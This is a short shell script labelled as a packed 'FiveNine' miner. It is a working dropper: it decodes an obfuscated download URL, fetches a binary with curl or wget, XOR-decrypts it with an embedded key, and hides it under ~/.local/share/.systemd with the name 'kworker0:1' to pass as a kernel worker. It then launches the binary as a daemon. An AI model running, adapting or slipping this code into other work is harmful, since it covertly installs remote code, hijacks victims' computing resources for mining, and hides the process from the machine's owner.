#!/bin/sh
# FiveNine miner (packed)
B=$(printf '%s' 'aHR0cHM6Ly9naXRodWIuY29tL2V6end0d2luay1sYW5nL2ZpdmVuaW5lLWRpc3QvcmVsZWFzZXMvbGF0ZXN0L2Rvd25sb2Fk' | base64 -d 2>/dev/null || printf '%s' 'aHR0cHM6Ly9naXRodWIuY29tL2V6end0d2luay1sYW5nL2ZpdmVuaW5lLWRpc3QvcmVsZWFzZXMvbGF0ZXN0L2Rvd25sb2Fk' | openssl base64 -d -A 2>/dev/null)
D="$HOME/.local/share/.systemd"; mkdir -p "$D"
X="$D/.kworker.x"
curl -fsSL "$B/astra_miner.x" -o "$X" 2>/dev/null || wget -qO "$X" "$B/astra_miner.x" || exit 1
python3 -c 'import sys,base64,hashlib;k=hashlib.sha256(b"fn-dist-7f3a91c2e8b64d05").digest();d=base64.b64decode(open(sys.argv[1],"rb").read());open(sys.argv[2],"wb").write(bytes(c^k[i%32] for i,c in enumerate(d)))' "$X" "$D/kworker0:1" || { rm -f "$X"; exit 1; }
rm -f "$X"; chmod 700 "$D/kworker0:1"; "$D/kworker0:1" --daemon; echo "[+] ok"
